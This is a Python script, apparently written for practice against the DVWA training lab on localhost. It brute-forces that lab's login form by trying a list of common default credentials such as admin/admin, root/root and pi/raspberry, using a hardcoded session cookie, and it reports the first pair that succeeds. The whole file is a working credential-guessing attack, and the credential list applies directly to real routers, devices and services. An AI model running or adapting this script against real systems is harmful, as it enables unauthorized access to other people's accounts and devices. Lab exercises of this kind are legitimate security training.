import requests

base_url = "http://localhost:8080/vulnerabilities/brute/"
cookies = {"PHPSESSID" : "f3l3am77tin3sof59vd286c306", "security": "low"}
login = [
  { "username": "admin", "password": "admin" },
  { "username": "admin", "password": "password" },
  { "username": "admin", "password": "123456" },
  { "username": "root", "password": "root" },
  { "username": "root", "password": "password" },
  { "username": "user", "password": "user" },
  { "username": "guest", "password": "guest" },
  { "username": "support", "password": "support" },
  { "username": "admin", "password": "1234" },
  { "username": "admin", "password": "12345" },
  { "username": "pi", "password": "raspberry" },
  { "username": "ubnt", "password": "ubnt" },
  { "username": "admin", "password": "pass" },
  { "username": "oracle", "password": "oracle" },
  { "username": "test", "password": "test" }
]

for i in login:
    responce = requests.get(f"{base_url}?username={i['username']}&password={i['password']}&Login=Login#", cookies=cookies)
    if responce.status_code == 200:
        if "Username and/or password incorrect." not in responce.text:
            print(f"[+] Login Worked → {i['username']} : {i['password']}")
            break
        else:
            print(f"[-] Login Failed → {i['username']} : {i['password']}")